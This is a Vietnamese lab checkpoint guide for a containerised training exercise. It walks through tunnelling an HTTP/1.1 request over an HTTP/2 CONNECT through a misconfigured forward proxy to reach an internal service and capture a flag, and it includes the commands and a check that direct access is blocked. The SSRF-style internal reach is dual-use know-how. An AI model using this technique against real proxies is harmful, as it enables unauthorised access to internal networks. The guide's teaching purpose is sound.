# CP2 — Tunnel tới dịch vụ nội bộ

## Mục tiêu

Dùng một tunnel `CONNECT` đã `200` để gửi một request HTTP/1.1 qua proxy tới
`internal-a:80`, lấy về flag; sau đó chứng minh `internal-a` chỉ tiếp cận được
qua proxy và client không thể nhắm đích ngoài `targets.txt`.

## Chuẩn bị

```bash
cd lab/lab09-http2-connect
./script.sh up
docker compose ps            # chờ proxy = healthy
```

## Bước 1 — Lấy flag qua tunnel

```bash
docker compose exec attacker client -mode tunnel -target internal-a:80
```

Client mở một `CONNECT internal-a:80`, chờ `:status 200`, rồi gửi (dưới dạng
`DATA` frame trên chính stream đó) một request HTTP/1.1 tối thiểu và đọc response:

```text
GET / HTTP/1.1
Host: internal-a
Connection: close
```

Output mong đợi kết thúc bằng:

```text
    <p>FLAG: LAB09{h2_connect_tunnel_reached_internal}</p>
```

Lưu ý cơ chế: proxy `dynamic_forward_proxy` phân giải `:authority` (`internal-a`)
tại thời điểm request và mở TCP tới cổng 80 trên mạng `internal`. Không có
allowlist và không chặn RFC1918 nên tunnel chạm tới dịch vụ nội bộ.

## Bước 2 — Chứng minh "chỉ qua proxy"

Request trực tiếp từ `attacker` tới `internal-a` (không qua proxy) phải fail vì
`internal-a` nằm trên mạng `internal: true`, `attacker` chỉ ở `edge`:

```bash
docker compose exec attacker curl -s --max-time 4 http://internal-a/ \
  && echo REACHED-BAD || echo "blocked (good)"
```

Mong đợi: `blocked (good)` (curl exit ≠ 0 — không có route/không phân giải).

| Kiểm tra | PASS cần thấy |
| --- | --- |
| Tunnel qua proxy | trả `LAB09{...}` |
| Trực tiếp `attacker → internal-a` | fail (blocked) |

Đối chiếu hai kết quả này là bằng chứng: đường duy nhất tới nội bộ là **qua
tunnel của proxy**, không phải do `internal-a` tự lộ.

## Bước 3 — Controlled capability

Client phải từ chối đích không nằm trong `attacker/targets.txt`:

```bash
docker compose exec attacker client -mode tunnel -target 8.8.8.8:53
```

Mong đợi:

```text
error: target "8.8.8.8:53" not in targets.txt (controlled capability: no arbitrary destinations)
```

Đây là ràng buộc controlled-capability: công cụ chỉ chạm các đích cố định trong
lab, không có mở rộng dải/CIDR, không thành scanner tổng quát.

## Bài nộp và kết luận

Nộp: raw output tunnel chứa flag, bằng chứng request trực tiếp thất bại, bằng
chứng client từ chối đích ngoài danh sách. Kết luận rõ: đây là reach mạng nội bộ
(SSRF) qua forward proxy HTTP/2 sai cấu hình — proxy chấp nhận CONNECT tới đích
động không kiểm soát, không phải do dịch vụ nội bộ mở ra ngoài.
